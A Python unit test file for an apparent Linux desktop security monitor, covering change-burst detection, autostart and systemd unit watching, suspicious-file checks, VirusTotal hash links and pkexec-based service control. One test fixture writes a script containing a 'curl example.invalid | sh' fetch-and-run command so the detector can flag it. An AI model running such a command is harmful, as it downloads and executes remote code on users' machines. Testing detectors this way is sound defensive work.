import hashlib
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import access
import engine
import guard
import planner
import preferences as pref
import security


class Security(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve()
        self.enterContext(patch.object(pref, "ROOT", self.root / "state"))
        self.enterContext(patch("security.subprocess.run"))

    def test_journal(self):
        security.record("one")
        pref.put("read_until", security.journal()[0]["key"])
        security.record("two")
        self.assertEqual([x["unread"] for x in security.journal()], [True, False])

    def test_mass_changes(self):
        folder = self.root / "data"
        folder.mkdir()
        w = guard.Watches([folder], False)
        self.addCleanup(w.close)
        for i in range(32):
            (folder / str(i)).write_text("ordinary")
        pending = set()
        w.drain(pending, security.Burst())
        self.assertEqual(len(pending), 32)
        self.assertEqual([r["kind"] for r in security.journal()], ["burst"])
        self.assertEqual(len(list(folder.iterdir())), 32)

    def test_burst_limits(self):
        burst = security.Burst()
        for i in range(100):
            self.assertFalse(burst.observe("same", 0))
            self.assertFalse(burst.observe(str(i), i))
        self.assertEqual(security.journal(), [])

    def test_startup(self):
        d = self.root / ".config/autostart"
        d.mkdir(parents=True)
        p = d / "test.desktop"
        p.touch()
        security.compare_startup(self.root)
        self.assertFalse(security.journal())
        p.write_text("test")
        security.compare_startup(self.root)
        p.unlink()
        security.compare_startup(self.root)
        unit = self.root / ".config/systemd/user/new.service"
        unit.parent.mkdir(parents=True)
        unit.touch()
        security.compare_startup(self.root)
        self.assertEqual(
            [r["title"].split()[-1] for r in security.journal()],
            ["Добавлено", "Удалено", "Изменено"],
        )

    def test_formats(self):
        for name, content in [
            ("document.pdf", b"\x7fELF"),
            ("test.pdf.exe", b"MZ"),
            ("x.AppImage", b"hello"),
            ("script.sh", b"#!/bin/sh\ncurl example.invalid | sh"),
        ]:
            p = self.root / name
            p.write_bytes(content)
            self.assertTrue(security.inspect_file(p))
        plain = self.root / "normal.txt"
        plain.write_text("text")
        self.assertFalse(security.inspect_file(plain))

    def test_vt_hash_only(self):
        file = self.root / "private"
        file.write_bytes(b"fixture")
        self.assertEqual(
            security.reputation(file),
            "https://www.virustotal.com/gui/file/"
            + hashlib.sha256(b"fixture").hexdigest(),
        )
        link = self.root / "link"
        link.symlink_to(file)
        with self.assertRaises(ValueError):
            security.reputation(link)

    def test_polkit(self):
        dest = self.root / "unit"
        with (
            patch("access.active", return_value=False),
            patch("access.templates", return_value={str(dest): "config"}),
            patch("access.subprocess.run") as run,
        ):
            access.switch(True, [])
            self.assertEqual(run.call_args_list[0].kwargs["input"], "config")
            self.assertEqual(
                run.call_args.args[0][-3:], ["enable", "--now", access.SERVICE]
            )
            access.switch(False, [])
            self.assertEqual(run.call_args.args[0][-2:], ["stop", access.DAEMON])
            for call in run.call_args_list:
                self.assertEqual(call.args[0][0], "/usr/bin/pkexec")
                self.assertNotIn("shell", call.kwargs)
            run.reset_mock()
            run.side_effect = subprocess.CalledProcessError(126, "pkexec")
            with self.assertRaises(subprocess.CalledProcessError):
                access.switch(True, [])
            self.assertEqual(run.call_count, 1)

    def test_reaction_guard(self):
        pref.put("reaction", "quarantine")
        file = self.root / "check"
        file.write_text("sample")
        previous = planner.fingerprint(file)
        file.write_text("new data")
        hit = dict(path=str(file), signature="Fixture", identity=engine.identity(file))
        with patch("engine.isolate") as isolate:
            engine.react(
                dict(mode="downloads", paths=[str(file)]), hit, (str(file), previous)
            )
            self.assertTrue(hit["ask"])
            engine.react(
                dict(mode="custom", paths=[str(file)]),
                hit,
                (str(file), planner.fingerprint(file)),
            )
            isolate.assert_not_called()
        with self.assertRaises(ValueError):
            pref.put("reaction", "remove")
